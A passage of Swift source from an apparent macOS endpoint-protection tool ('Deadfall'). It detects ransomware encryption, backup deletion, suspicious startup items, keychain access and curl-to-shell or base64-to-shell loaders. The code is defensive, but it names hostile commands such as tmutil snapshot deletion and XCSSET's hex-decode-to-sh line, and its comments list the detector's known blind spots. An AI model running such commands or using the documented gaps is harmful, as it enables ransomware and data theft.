                           "\(t.exe) has no developer signature and runs from a folder any process can write to.", freeze: false)
            }
            let dir = (t.exe as NSString).deletingLastPathComponent
            if dir == cfg.home && t.name.hasPrefix(".") {
                return hit("hidden-home-binary", .high, "Hidden program started from your home folder",
                           "\(t.exe) is a hidden, unsigned program, a known macOS backdoor pattern.", freeze: true)
            }
        }
        return nil
    }

    /// Folders that hold the user's own files, the ones ransomware encrypts.
    var protectedRoots: [String] {
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        return ["Documents/", "Desktop/", "Pictures/", "Movies/", "Music/", "Library/Mobile Documents/com~apple~CloudDocs/"].map { home + $0 }
    }

    func onWrite(_ p: Proc, _ path: String) -> Verdict? {
        guard protectedRoots.contains(where: path.hasPrefix),
              !path.contains("/."), !path.contains("/node_modules/"), !path.hasSuffix(".c9r"),   // dev folders, Cryptomator vaults
              // A copy of one of Apple's tools outside the sealed system is still a platform binary, but no service of macOS's.
              !p.platform || !sealed(p.exe) || WriteWatch.scriptable.contains(p.tool),
              !cfg.trusted.contains(where: { $0.matches(p) }),                                     // a backup app you trust writing its packs
              WriteWatch.looksEncrypted(path) else { return nil }
        // Per process group: a script that starts one openssl per file is one encryptor, not hundreds of one-file ones.
        let key = p.group > 1 ? -p.group : p.pid
        let n = writes.record(key, path)
        guard n >= WriteWatch.threshold else { return nil }
        let affected = writes.take(key)
        return Verdict(rule: "ransomware", severity: .critical, title: "\(p.name) is encrypting your files",
                       detail: "It rewrote \(n) of your files with unreadable, random-looking data in under \(Int(WriteWatch.window)) seconds, the way ransomware works.",
                       freeze: true, target: path, affected: affected)
    }

    func onPersistence(_ btm: [String: Any]) -> Verdict? {
        let exe = btm["executable_path"] as? String ?? ""
        let item = btm["item"] as? [String: Any] ?? [:]
        var url = item["item_url"] as? String ?? ""
        // A login item inside an app comes relative to the app: where it really is decides how much it weighs.
        if !url.isEmpty, !url.hasPrefix("/"), !url.contains("://"), let app = (item["app_url"] as? String).flatMap(Self.filePath) { url = app + "/" + url }
        if ownStartupItem(exe: exe, url: url) { return nil }
        let by = Proc(btm["instigator"])
        let shown = exe.isEmpty ? url : exe
        let who = exe.isEmpty ? Self.filePath(url).flatMap(signedBy) : signedBy(exe)
        let risky = ["/tmp/", "/private/tmp/", "/Users/Shared/"].contains(where: shown.hasPrefix)
            || shown.contains("/.")
            || (!exe.isEmpty && [nil, "adhoc", "self-signed"].contains(who))
        // Apple's program as a startup item runs what its plist hands it (AMOS's com.finder.helper is /bin/bash ~/.agent):
        // known by its plist too, so one /bin/bash item doesn't hide every later one.
        let wrapper = who == "apple" && !exe.isEmpty && url.hasSuffix(".plist")
        if !risky, let who, !["adhoc", "self-signed"].contains(who), !shown.contains("\n"), !shown.contains("\t"), !url.contains("\n") {
            let key = shown + "\t" + who + (wrapper ? "\t" + url : "")
            if knownStartup.contains(key) { return nil }
            rememberStartup(key)
        }
        return Verdict(rule: "persistence", severity: risky ? .high : .medium, title: "New startup item",
                       detail: "\(shown) will now start automatically" + (wrapper ? ", as \(Self.filePath(url) ?? url) tells it" : "") + (by.exe.isEmpty ? "." : ", added by \(by.name)."),
                       freeze: false, target: shown)
    }
}

extension Engine {
    /// Deadfall's own startup items, which installing or updating it registers with macOS: known by what they are, never by
    /// name. The helper at its path, from its LaunchDaemon, everything down to both only root's to change, and its code
    /// this helper's own or the helper the installed app carries: an update puts the new helper in place while the old
    /// one still runs, after the app that carries it. Or the app itself as a login item, where only root can change it,
    /// signed as Deadfall's app and carrying this very helper. A copy of either anywhere else, or changed, is anyone's.
    func ownStartupItem(exe: String, url: String) -> Bool {
        let item = Self.filePath(url), carried = cfg.app + "/Contents/Resources/deadfalld"
        let appIsRoots = cfg.app.hasPrefix("/Applications/")
            && [cfg.app, cfg.app + "/Contents", cfg.app + "/Contents/MacOS", cfg.app + "/Contents/Resources", appExe, carried].allSatisfy(rootOnly)
        let carries = appIsRoots ? codeOf(carried)?.hash : nil
        if exe == helperPath, item == nil || item == plistPath,
           ["/Library", "/Library/PrivilegedHelperTools", helperPath, "/Library/LaunchDaemons", plistPath].allSatisfy(rootOnly),
           let helper = codeOf(helperPath), helper.id == "local.deadfall.daemon", helper.hash == runningHash || helper.hash == carries {
            return true
        }
        if exe == appExe || (exe.isEmpty && item == cfg.app), appIsRoots, let me = runningHash, carries == me,
           codeOf(cfg.app)?.id == "local.deadfall.app" {
            return true
        }
        return false
    }

    /// A startup item's file URL as a path, without a trailing slash.
    static func filePath(_ url: String) -> String? {
        guard !url.isEmpty else { return nil }
        let p = url.hasPrefix("file://") ? (URL(string: url)?.path ?? "") : url
        return p.count > 1 && p.hasSuffix("/") ? String(p.dropLast()) : p
    }
}

// MARK: - Downloads, loaders and backups

extension Engine {
    /// Where a program just downloaded runs from, in words. nil: anywhere else, such as your projects or /Applications.
    static func downloadPlace(_ path: String, home: String) -> String? {
        if path.hasPrefix((home.hasSuffix("/") ? home : home + "/") + "Downloads/") { return "your Downloads folder" }
        if path.hasPrefix("/Volumes/"), let disk = path.split(separator: "/").dropFirst().first { return "the disk “\(disk)”" }
        // Apps opened straight from Downloads or a disk image run from a hidden copy macOS makes.
        if path.range(of: #"^/private/var/folders/[^/]+/[^/]+/T/AppTranslocation/"#, options: .regularExpression) != nil { return "a download" }
        return nil
    }

    /// tmutil and diskutil commands that delete backups or snapshots, or stop new ones: ransomware's first step.
    static func backupWipe(_ t: Proc, _ args: [String]) -> String? {
        guard t.platform, ["tmutil", "diskutil"].contains(t.tool) else { return nil }
        let a = args.dropFirst().map { $0.lowercased() }
        if t.tool == "tmutil", let verb = a.first,
           ["delete", "deletelocalsnapshots", "thinlocalsnapshots", "disable", "disablelocal", "removedestination"].contains(verb) { return "tmutil \(verb)" }
        if t.tool == "diskutil", a.count > 1, ["apfs", "ap"].contains(a[0]), a[1] == "deletesnapshot" { return "diskutil apfs deleteSnapshot" }
        return nil
    }

    /// Typed by you at a prompt, in any terminal (Terminal, iTerm2, tmux, VS Code, ssh, a shell inside a shell): it has a
    /// terminal, and the shell above it (past sudo) gave it a job of its own, as a prompt does for every command. A script's
    /// commands share the script's group, so `script … login -f … zsh -c 'tmutil …'` doesn't pass. System Settings counts too.
    // Limit: a script that turns job control on (set -m) under a pty, or a .command file Terminal opens, looks typed; and a
    // command pasted straight into Terminal is you as far as this can tell. The clipboard guard warns before that paste.
    static func typedByYou(_ t: Proc, _ up: [Proc]) -> Bool {
        if up.contains(where: { $0.platform && $0.exe.hasPrefix("/System/Applications/System Settings.app/") }) { return true }
        let sudos = up.prefix { $0.platform && $0.name == "sudo" }
        let job = sudos.last?.group ?? t.group                      // what the shell started: the command, or the sudo running it
        guard t.tty, let sh = up.dropFirst(sudos.count).first, sh.platform, shells.contains(sh.name), sh.group > 1, job > 1 else { return false }
        return job != sh.group
    }

    /// sudo's own options, before the command it runs: -u root's value is skipped.
    static func sudoFlags(_ words: [String]) -> [String] {
        var out: [String] = [], i = 0
        while i < words.count, words[i].hasPrefix("-"), words[i] != "--" {
            out.append(words[i])
            i += ["-u", "-g", "-h", "-p", "-C", "-D", "-R", "-r", "-t", "-T", "-U", "--user", "--group", "--prompt"].contains(words[i]) ? 2 : 1
        }
        return out
    }
    /// The script file osascript was handed (osascript [-l language] [-s flags] file), lowercased, up to 512 KB: only a plain
    /// file its own account owns, so root never reads another's for it, opened as the file it checked (never a link, a pipe or
    /// a device), and off the event loop, as it can sit on a disk that stopped answering. nil for -e, or a script on its input.
    /// `unreadScript` for one that couldn't be read in time: a stealer can stall the read with a first script on a dead
    /// network disk, then show its dialog from anywhere it can write while the check is skipped.
    static let unreadScript = "<unread>"
    static func osaScript(_ args: [String], cwd: String, euid: Int) -> String? {
        var i = 1
        while i < args.count, args[i].hasPrefix("-"), args[i] != "-" {
            if args[i].hasPrefix("-e") { return nil }
            i += ["-l", "-s"].contains(args[i]) ? 2 : 1
        }
        guard i < args.count, args[i] != "-", euid >= 0 else { return nil }
        let path = args[i].hasPrefix("/") ? args[i] : cwd + "/" + args[i]
        let read = bounded(0.3, gate: scriptFree) { () -> String? in
            var st = stat(), ft = stat()
            guard lstat(path, &st) == 0, st.st_mode & S_IFMT == S_IFREG, Int(st.st_uid) == euid else { return nil }
            let fd = Darwin.open(path, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC)
            guard fd >= 0 else { return nil }
            defer { close(fd) }
            guard fstat(fd, &ft) == 0, ft.st_dev == st.st_dev, ft.st_ino == st.st_ino else { return nil }
            var buf = [UInt8](repeating: 0, count: min(Int(ft.st_size), 512 << 10))
            let n = Darwin.read(fd, &buf, buf.count)
            return n > 0 ? String(decoding: buf.prefix(n), as: UTF8.self).lowercased() : nil
        }
        // Anywhere: every attempt to spare macOS's own folders by their spelling had a way around it ("..", "//", "ſ",
        // a symlink out of /usr). Only matters while another script's read is stuck, which is rare.
        guard let read else { return unreadScript }
        return read
    }
    /// security's command, after its own options (-q, -v, -i, -p prompt).
    static func securityVerb(_ words: [String]) -> String {
        var i = 0
        while i < words.count, words[i].hasPrefix("-") { i += words[i] == "-p" ? 2 : 1 }
        return i < words.count ? words[i] : ""
    }
    /// security's commands that only show what's there, each with the options that would make it change something instead:
    /// list-keychains -s or default-keychain -s could send new passwords to a keychain someone else holds the password to.
    static let securityCommands: [String: String] = ["find-identity": "", "find-certificate": "", "show-keychain-info": "",
                                                     "list-keychains": "s", "default-keychain": "s", "login-keychain": "s"]
    /// Apple's tools that read your keychain for their own work. Not pkgbuild or productbuild, which pack any folder you
    /// name, the keychain's too, into an installer.
    static let keychainClients: Set = ["com.apple.security.codesign", "com.apple.ssh", "com.apple.ssh-add", "com.apple.ssh-agent", "com.apple.productsign"]
    /// Apple's security tool, by its signature, started with one of those commands and only -q or -v before it, as its exec
    /// recorded: what a build picking its signing key asks. Never -i or -p, which read more commands from its input, nor
    /// find-generic-password, dump-keychain, export or unlock-keychain.
    static func securityShows(_ p: Proc) -> Bool {
        guard p.platform, p.signingID == "com.apple.security", let start = p.start,
              let run = lineage.security[p.pid], run.start == start else { return false }
        let words = Array(run.args.dropFirst())
        guard let at = words.firstIndex(where: { !$0.hasPrefix("-") }), let setters = securityCommands[words[at]],
              words[..<at].allSatisfy({ $0.count > 1 && $0.dropFirst().allSatisfy("qv".contains) }) else { return false }
        return !words[(at + 1)...].contains { $0.hasPrefix("-") && $0.contains(where: setters.contains) }
    }
    /// The files curl is told to send: -T, --upload-file, -d @file and its kin, --json @file, -F name=@file or =<file.
    static func uploads(_ words: [String]) -> [String] {
        var out: [String] = [], i = 0
        let long: Set = ["--upload-file", "--data", "--data-binary", "--data-ascii", "--data-urlencode", "--json", "--form"]
        while i < words.count {
            let w = words[i]; i += 1
            var flag = "", value: String?
            if long.contains(w) { flag = w; value = i < words.count ? words[i] : nil; i += 1 }
            else if w.hasPrefix("-"), !w.hasPrefix("--"), let k = w.dropFirst().firstIndex(where: { "TdF".contains($0) }) {
                // Short flags run together (-sT file, -T/tmp/x): the value is what follows the letter, or the next word.
                flag = "-" + String(w[k])
                let rest = w[w.index(after: k)...]
                if !rest.isEmpty { value = String(rest) } else { value = i < words.count ? words[i] : nil; i += 1 }
            }
            guard let v = value?.trimmingCharacters(in: CharacterSet(charactersIn: "'\"")) else { continue }
            if ["-T", "--upload-file"].contains(flag) { if v != "-" { out.append(v) } }
            else if ["-F", "--form"].contains(flag) {
                if let r = v.range(of: "=@") ?? v.range(of: "=<") { out.append(String(v[r.upperBound...].prefix { $0 != ";" })) }
            } else if let at = v.firstIndex(of: "@"), !v[..<at].contains("="), v.index(after: at) < v.endIndex, v[v.index(after: at)...] != "-" {
                out.append(String(v[v.index(after: at)...]))
            }
        }
        return out
    }

    /// Script Editor, or an app made from an AppleScript, running a script's shell commands.
    static func scriptHost(_ p: Proc) -> Bool {
        (p.platform && ["/Script Editor.app/Contents/MacOS/Script Editor", "/Automator.app/Contents/MacOS/Automator"].contains(where: p.exe.hasSuffix))
            || p.exe.hasSuffix(".app/Contents/MacOS/applet") || p.exe.hasSuffix(".app/Contents/MacOS/Automator Application Stub")
    }

    /// Xcode's build service, which runs a project's Run Script phases: XCSSET hides echo HEX | xxd -p -r | sh in one.
    static func buildHost(_ p: Proc) -> Bool { ["/SWBBuildService", "/XCBBuildService"].contains(where: p.exe.hasSuffix) }

    /// Started by its own app: the program and the one that started it sit in the same .app bundle.
    static func sameApp(_ exe: String, _ by: String) -> Bool {
        guard let r = exe.range(of: ".app/") else { return false }
        return by.hasPrefix(exe[..<r.upperBound])
    }

    /// Files inside a Time Machine backup: HFS backup folders, and the disk images network backups live in.
    // Limit: APFS backup disks keep backups as snapshots, deleted with tmutil or diskutil apfs deleteSnapshot (watched above).
    // Erasing the whole backup disk (diskutil eraseDisk, eraseVolume, apfs deleteVolume) isn't: the command alone can't tell a
    // backup disk from a RAM disk a script sets up, and that needs a volume lookup. Renaming a network backup away then deleting
    // it, or rewriting its band files in place, isn't seen either: after the rename its machine ID is no longer at the old path.
    static func backupFile(_ path: String) -> Bool {
        path.hasPrefix("/Volumes/") && ["/Backups.backupdb/", ".backupbundle/", ".sparsebundle/"].contains(where: path.contains)
    }

    func onBackupDelete(_ p: Proc, _ path: String, _ now: Date) -> Verdict? {
        // A disk image of your own isn't a backup: Time Machine's carry its machine ID at the top.
        if let r = path.range(of: ".sparsebundle/"), !path.contains("com.apple.TimeMachine."),
           !exists(path[..<r.upperBound] + "com.apple.TimeMachine.MachineID.plist") { return nil }
        // Apple's services may (backupd, Finder emptying the Trash, disk image helpers); its tools in /bin and /usr/bin, and its
        // delete and script tools anywhere, say nothing about who drove them.
        // rm -rf deletes thousands: one look per group a minute, before the ancestry check reads signatures.
        guard !(p.platform && Self.sealedRoots.contains(where: p.exe.hasPrefix) && !Self.deleteTools.contains(p.name)), !cfg.trusted.contains(where: { $0.matches(p) }),
              chains.first("backup|\(p.group)", now), !Self.typedByYou(p, ancestry(p.ppid)) else { return nil }
        return Verdict(rule: "backup-wipe", severity: .critical, title: "\(p.name) is deleting your backups",
                       detail: "\(p.exe) deleted \(path). Ransomware removes Time Machine backups before it encrypts your files.", freeze: true, target: path)
    }

    /// Loader chains: a script fetched from the internet, or decoded from base64, that actually runs. Clear chains freeze;
    /// a fetch and a shell that aren't plainly joined only alert (pipe-to-shell, in onExec). Official installers run.
    func loader(_ t: Proc, _ args: [String], script: String?, cwd: String, now: Date) -> Verdict? {
        let words = Array(args.dropFirst())
        func hit(_ how: String) -> Verdict {
            Verdict(rule: "loader", severity: .high, title: "A downloaded script is running",
                    detail: how + " Paste-this-into-Terminal attacks and fake installers start this way. If you didn't just start an installer you trust, end it.",
                    freeze: true, target: t.exe)
        }
        let interpreter = (t.platform && Self.shells.contains(t.tool)) || t.tool == "osascript"
        // Joining separate processes by group only where you're at a terminal: a script run by launchd, cron or a menu bar
        // app keeps all its commands in one group, so a fetch and a later heredoc fed to osascript would look like a pipe.
        // An official installer's group runs what it fetches itself (rustup runs curl --help, Deno curls its version).
        // Limit: a script you run in Terminal that saves $(curl …) and feeds a heredoc to a shell within 2 s still looks
        // like a pipe, and curl URL | (sleep 3; bash) is past the window; matching the pipe itself needs exec's fd list.
        // Script Editor and AppleScript apps run a lure's commands with no terminal, each pipe in their group: joined too. So
        // does an app run from Downloads, a disk image or App Translocation (a notarized dropper's curl … | osascript).
        // Limit: not one dragged to Applications first.
        var joined: Bool?
        func join() -> Bool {
            if let joined { return joined }
            let j = !chains.isTrusted(t.group, now) && (t.tty || ancestry(t.ppid).contains(where: {
                Self.scriptHost($0) || (!$0.platform && Self.downloadPlace($0.exe, home: cfg.home) != nil) }))
            joined = j
            return j
        }
        // An Xcode Run Script phase decoding text into a shell (XCSSET's echo HEX | xxd -p -r | sh): no terminal, its own group.
        // Decodes only: a phase's curl > file and a later heredoc to sh would look like a pipe. The decoded stage's curl | sh is frozen with it.
        func xcodeDecode() -> Bool { !chains.isTrusted(t.group, now) && ancestry(t.ppid).contains(where: Self.buildHost) }
        if let (from, into) = Loader.unpacks(t.tool, words, cwd: cwd) { chains.unpacked(from, into: into, t, now) }
        var command: String?
        if Loader.fetchers.contains(t.tool) {
            let f = Loader.Fetch(words, cwd: cwd, wget: t.tool == "wget")
            guard !f.urls.isEmpty else { return nil }                                  // curl --help, curl -V
            chains.fetched(f, t, now)
            if f.official {
                if f.toStdout && chains.recentReader(t.group, now) { chains.trust(t.group, now) }
                return nil
            }
            if f.toStdout && chains.recentReader(t.group, now) && join() { return hit("\(t.name) fetched \(f.shown) and a shell is running it as it arrives.") }
        } else if Loader.decodes(t.tool, words) {
            chains.decoded(t.group, now)
            if chains.recentReader(t.group, now) && (join() || xcodeDecode()) { return hit("Text decoded from base64 is going straight into a shell.") }
        } else if interpreter || t.tool == "sudo" {
            let (name, rest) = t.tool == "sudo" ? Loader.wrapped(words) : (t.tool, words)
            // Not a shell that leads its own group: that's a prompt (a terminal's login shell, tmux, VS Code, a shell you
            // started by hand), and its group is where the rc files' own $(curl …) run. The end of a pipe never leads it.
            if Loader.interpreters.contains(name), Loader.readsStdin(name, rest, script: script), t.pid != t.group {
                chains.reader(t.group, now)
                if let f = chains.recentFetch(group: t.group, now) {
                    // Only an official script actually piped into a shell trusts the group, not just fetching its address.
                    if f.fetch.official { chains.trust(t.group, now) }
                    else if join() { return hit("\(name) is running what \(f.tool) fetched from \(f.fetch.shown).") }
                }
                if chains.recentDecode(t.group, now) && (join() || xcodeDecode()) { return hit("\(name) is running text decoded from base64.") }
            }
            if name == "osascript" {
                // AppleScript loaders hide the shell command inside do shell script "…".
                let text = rest.joined(separator: " ")
                command = Loader.captures(Loader.doShellScript, in: text).map { $0.replacingOccurrences(of: #"\""#, with: "\"") }.joined(separator: "\n")
            } else if let c = rest.firstIndex(where: Loader.isDashC), c + 1 < rest.count {
                let body = rest[c + 1]
                command = body
                // bash -c "$(curl -fsSL URL)": the shell gets the script itself, after the curl its parent shell ran just before.
                // Not make, which runs one recipe line's curl and a later long recipe line the same way.
                // Limit: the size, newline and 15 s gates are the sender's to choose (a one-line payload, a slow server);
                // eval "$(curl …)" and source <(curl …) typed at a prompt start no new shell at all. The paste guard covers those.
                if !body.dropFirst(511).isEmpty, has(body, "\n"), let f = chains.recentFetch(parent: t.ppid, now),
                   ancestry(t.ppid).first.map({ $0.platform && Self.shells.contains($0.name) }) == true {
                    if f.fetch.official { chains.trust(t.group, now) } else { return hit("\(name) is running a script \(f.tool) just fetched from \(f.fetch.shown).") }
                }
            }
        }
        if let command, !command.isEmpty {
            let s = Loader.scan(command, cwd: cwd)
            if let f = s.fetches.first(where: { !$0.official }) { return hit("It fetches \(f.shown) and runs it in one go.") }
            if s.decoded { return hit("It decodes hidden text from base64 and runs it.") }
            if s.ran { return hit("It downloads a program and runs it.") }
            if !s.fetches.isEmpty { chains.trust(t.group, now) }                              // Homebrew's own install steps
        }
        // A file curl or wget just wrote to a temporary folder ($TMPDIR too), ~/Library, ~/.cache or ~/.local, made runnable
        // and run in the same group, or by the same shell: at a prompt each command of `a && b && c` gets a group of its own.
        // Limit: `curl URL > /tmp/x` typed at a prompt isn't joined: the redirect never reaches curl's arguments.
        // Also any hidden folder in your home, straight in your home, and for a program with no developer signature, anywhere.
        let home = cfg.home.hasSuffix("/") ? cfg.home : cfg.home + "/"
        let unsigned = !t.platform && t.teamID.isEmpty
        for path in [t.exe, script, interpreter ? Loader.operand(args) : nil].compactMap({ $0 }).map(Loader.real)
        where ["/private/tmp/", "/private/var/tmp/", "/private/var/folders/", "/Users/Shared/", home + "Library/", home + ".cache/", home + ".local/"].contains(where: path.hasPrefix)
            || (path.hasPrefix(home) && { let rest = path.dropFirst(home.count); return rest.hasPrefix(".") || rest.contains("/.") || !rest.contains("/") }())
            || (unsigned && path == Loader.real(t.exe)) {
            if let f = chains.wrote(path, group: t.group, ppid: t.ppid, now) { return hit("It runs \(path), which \(f.tool) downloaded from \(f.fetch.shown) moments ago.") }
        }
        return nil
    }
}

/// Recent downloads, base64 decodes and shells reading a script from their input, by process group, so a pipeline
/// whose parts start as separate processes (curl URL | bash) can be joined up.
final class ChainWatch {
    struct Seen { let fetch: Loader.Fetch; let tool: String; let group: Int32; let ppid: Int32; let at: Date }
    static let pipe: TimeInterval = 2           // both ends of a pipe start together
    static let substitution: TimeInterval = 15  // bash -c "$(curl …)" starts once the download is done
    static let run: TimeInterval = 120          // curl -o, chmod +x, run
    private var fetches: [Seen] = [], prune = 64
    private var readers: [Int32: Date] = [:], decodes: [Int32: Date] = [:], trusted: [Int32: Date] = [:], once: [String: Date] = [:]
    private var unmarked: [String: Date] = [:]

    /// Files, or folders, a script took the download mark off: what runs from them is still a download for a day.
    // Limit: kept in memory, so a helper restart forgets them.
    func stripped(_ paths: [String], _ now: Date, for ttl: TimeInterval = 86_400) {
        unmarked = unmarked.filter { $0.value > now }                   // when each stops counting
        guard unmarked.count < 512 else { return }
        for p in paths.prefix(64) { let k = p.hasSuffix("/") ? String(p.dropLast()) : p; unmarked[k] = max(unmarked[k] ?? now, now + ttl) }
    }
    func wasStripped(_ path: String, _ now: Date) -> Bool {
        unmarked.contains { $0.value > now && (path == $0.key || path.hasPrefix($0.key + "/")) }
    }
    /// An archive a download just wrote, unpacked: what's in the folder it went to counts as downloaded too.
    func unpacked(_ archive: String, into dir: String, _ t: Proc, _ now: Date) {
        guard let f = wrote(archive, group: t.group, ppid: t.ppid, now) else { return }
        var fetch = f.fetch
        fetch.outputs = [dir.hasSuffix("/") ? dir : dir + "/"]
        fetches.append(Seen(fetch: fetch, tool: f.tool, group: f.group, ppid: f.ppid, at: now))
    }

    func fetched(_ f: Loader.Fetch, _ t: Proc, _ now: Date) {
        // Expired ones go when the list doubles, not on every fetch: copying the list each time made a flood of curls quadratic.
        if fetches.count >= prune {
            fetches = fetches.filter { now.timeIntervalSince($0.at) < Self.run }
            prune = max(64, 2 * fetches.count)
        }
        fetches.append(Seen(fetch: f, tool: t.name, group: t.group, ppid: t.ppid, at: now))
    }
    func reader(_ g: Int32, _ now: Date) { readers = readers.filter { now.timeIntervalSince($0.value) < Self.pipe }; readers[g] = now }
    func decoded(_ g: Int32, _ now: Date) { decodes = decodes.filter { now.timeIntervalSince($0.value) < Self.pipe }; decodes[g] = now }
    /// An official installer runs in this group: what it downloads and runs is its own business.
    func trust(_ g: Int32, _ now: Date) { trusted = trusted.filter { now.timeIntervalSince($0.value) < Self.run }; trusted[g] = now }

    private func fresh(_ d: Date?, _ now: Date, _ window: TimeInterval) -> Bool { d.map { abs(now.timeIntervalSince($0)) < window } ?? false }
    func recentReader(_ g: Int32, _ now: Date) -> Bool { g > 1 && fresh(readers[g], now, Self.pipe) }
    func recentDecode(_ g: Int32, _ now: Date) -> Bool { g > 1 && fresh(decodes[g], now, Self.pipe) }
    func isTrusted(_ g: Int32, _ now: Date) -> Bool { fresh(trusted[g], now, Self.run) }
    func recentFetch(group g: Int32, _ now: Date) -> Seen? {
        g > 1 ? fetches.last { $0.group == g && $0.fetch.toStdout && fresh($0.at, now, Self.pipe) } : nil
    }
    func recentFetch(parent p: Int32, _ now: Date) -> Seen? {
        p > 1 ? fetches.last { $0.ppid == p && $0.fetch.toStdout && fresh($0.at, now, Self.substitution) } : nil
    }
    func wrote(_ path: String, group g: Int32, ppid p: Int32, _ now: Date) -> Seen? {
        guard g > 1, !isTrusted(g, now) else { return nil }
        return fetches.last { ($0.group == g || (p > 1 && $0.ppid == p)) && !isTrusted($0.group, now) && !$0.fetch.official
            && $0.fetch.outputs.contains { $0 == path || ($0.hasSuffix("/") && path.hasPrefix($0)) } && fresh($0.at, now, Self.run) }
    }
    /// True the first time a key is seen in a minute.
    func first(_ key: String, _ now: Date) -> Bool {
        if fresh(once[key], now, 60) { return false }
        once = once.filter { now.timeIntervalSince($0.value) < 60 }
        once[key] = now
        return true
    }
}

/// Reading shell command lines for downloads that run. Heuristic on purpose: quotes are dropped, not parsed.
enum Loader {
    /// Official installers, by exact address. Their one-liners are curl or wget, some flags and this one URL.
    /// get.docker.com isn't here: it's a Linux script.
    static let official: Set<String> = ["https://raw.githubusercontent.com/nicholaslegit-sys/deadfall/main/install.sh",       // Deadfall's own
                                        "https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh",
                                        "https://raw.githubusercontent.com/Homebrew/install/HEAD/uninstall.sh", "https://sh.rustup.rs",
                                        "https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh", "https://install.ohmyz.sh",
                                        "https://bun.sh/install", "https://deno.land/install.sh", "https://astral.sh/uv/install.sh",
                                        "https://claude.ai/install.sh", "https://get.pnpm.io/install.sh", "https://install.determinate.systems/nix"]
    static func isOfficial(_ url: String) -> Bool {
        official.contains(url) || url.range(of: #"^https://raw\.githubusercontent\.com/nvm-sh/nvm/v[0-9]+\.[0-9]+\.[0-9]+/install\.sh$"#, options: .regularExpression) != nil
    }
    // Limit: perl, python3, `script -q /dev/null bash` and `env bash` aren't joined across processes (python3 - is how
    // Poetry installs); the paste guard names perl and python, and sh -c text with them in it is scanned.
    static let interpreters: Set<String> = ["sh", "bash", "zsh", "dash", "ksh", "osascript"]
    /// Long options an official one-liner may carry.
    static let plainLong: Set<String> = ["--fail", "--silent", "--show-error", "--location", "--proto", "--tlsv1.2", "--tlsv1.3", "--compressed",
                                         "--progress-bar", "--quiet", "--https-only", "--no-verbose", "--fail-with-body"]
    static let fetchers: Set<String> = ["curl", "wget", "nscurl"]

    /// Text decoded into something runnable: base64 -d, openssl base64 -d, xxd -r.
    static func decodes(_ tool: String, _ w: [String]) -> Bool {
        switch tool {
        case "base64": return w.contains { ["-d", "-D", "--decode"].contains($0) }
        case "openssl": return w.contains("-d") && w.contains { ["base64", "-base64", "-a", "-A", "enc"].contains($0) }
        case "xxd": return w.contains { $0.hasPrefix("-") && !$0.hasPrefix("--") && $0.contains("r") }
        default: return false
        }
    }

    /// An archive unpacked, and the folder it goes to: unzip a.zip [-d dir], ditto -x a.zip dir, tar -xf a.tgz [-C dir].
    static func unpacks(_ tool: String, _ w: [String], cwd: String) -> (String, String)? {
        func place(_ p: String) -> String { real(p.hasPrefix("/") ? p : cwd + "/" + (p.hasPrefix("./") ? String(p.dropFirst(2)) : p)) }
        func after(_ f: String) -> String? { w.firstIndex(of: f).flatMap { $0 + 1 < w.count ? w[$0 + 1] : nil } }
        let plain = w.filter { !$0.hasPrefix("-") }
        switch tool {
        case "unzip":
            guard let a = plain.first else { return nil }
            return (place(a), place(after("-d") ?? cwd))
        case "ditto":
            guard w.contains(where: { $0.hasPrefix("-") && !$0.hasPrefix("--") && $0.contains("x") }), plain.count >= 2 else { return nil }
            return (place(plain[plain.count - 2]), place(plain[plain.count - 1]))
        case "tar":
            guard let first = w.first, !first.hasPrefix("--"), first.contains("x") else { return nil }
            guard let a = first.hasSuffix("f") && w.count > 1 ? w[1] : after("-f") ?? after("--file") else { return nil }
            return (place(a), place(after("-C") ?? cwd))
        default: return nil
        }
    }

    struct Fetch {
        var urls: [String] = [], outputs: [String] = [], toStdout = true, official = false
        var shown: String { urls.first.flatMap { URL(string: $0)?.host() } ?? urls.first ?? "the internet" }

        /// curl's or wget's words after its name: where it fetches from, where it writes, and whether it's only an official installer.
        init(_ words: [String], cwd: String = "", wget: Bool = false) {
            var other: [String] = [], out: [String] = [], remote = wget, odd = false, i = 0
            while i < words.count {
                let w = words[i]; i += 1
                if w.contains("://") { urls.append(w) }
                else if w.hasPrefix(">") {                                          // a redirect, in a command line's text
                    let to = String(w.drop { $0 == ">" })
                    if !to.isEmpty { out.append(to) } else if i < words.count { out.append(words[i]); i += 1 }
                } else if w.hasPrefix("--") {
                    if ["--output", "--output-document"].contains(w), i < words.count { out.append(words[i]); i += 1 }
                    else if w.hasPrefix("--output=") || w.hasPrefix("--output-document=") { out.append(String(w.drop { $0 != "=" }.dropFirst())) }
                    else if w == "--remote-name" { remote = true }
                    else if !Loader.plainLong.contains(w) { odd = true }
                } else if w.hasPrefix("-") && w.count > 1 {
                    let flags = w.dropFirst()
                    // -K- reads more addresses from the input, -x a proxy, -k skips the certificate: none in an official one-liner.
                    let cut = flags.firstIndex(of: wget ? "O" : "o") ?? flags.endIndex
                    if !flags[..<cut].allSatisfy({ (wget ? "qnv" : "fsSLqv#").contains($0) }) { odd = true }
                    if let k = flags.firstIndex(of: wget ? "O" : "o") {
                        let rest = flags[flags.index(after: k)...]
                        if !rest.isEmpty { out.append(String(rest)) } else if i < words.count { out.append(words[i]); i += 1 }
                    } else if !wget && flags.contains("O") { remote = true }
                } else { other.append(w) }                                  // a bare address, or a flag's value
            }
            func place(_ p: String) -> String { p.hasPrefix("/") || cwd.isEmpty ? p : cwd + "/" + (p.hasPrefix("./") ? String(p.dropFirst(2)) : p) }
            // curl and wget take evil.example/x for http://evil.example/x. The last word with a dot: a flag's value can come before it.
            if urls.isEmpty, let u = other.last(where: { $0.contains(".") }) { urls = ["http://" + u] }
            if out.isEmpty && remote, let u = urls.first.flatMap(URL.init(string:)) { out = [u.lastPathComponent.isEmpty || u.lastPathComponent == "/" ? "index.html" : u.lastPathComponent] }
            toStdout = out.isEmpty || out == ["-"]
            outputs = out.filter { $0 != "-" }.map { Loader.real(place($0)) }
            official = !odd && urls.count == 1 && Loader.isOfficial(urls[0]) && other.allSatisfy { $0 == "=https" }      // --proto '=https'
        }
    }

    /// /tmp and /var as the kernel names them.
    static func real(_ p: String) -> String { ["/tmp/", "/var/", "/etc/"].contains(where: p.hasPrefix) ? "/private" + p : p }
    static func base(_ w: String) -> String { (w.trimmingCharacters(in: CharacterSet(charactersIn: "({")) as NSString).lastPathComponent }
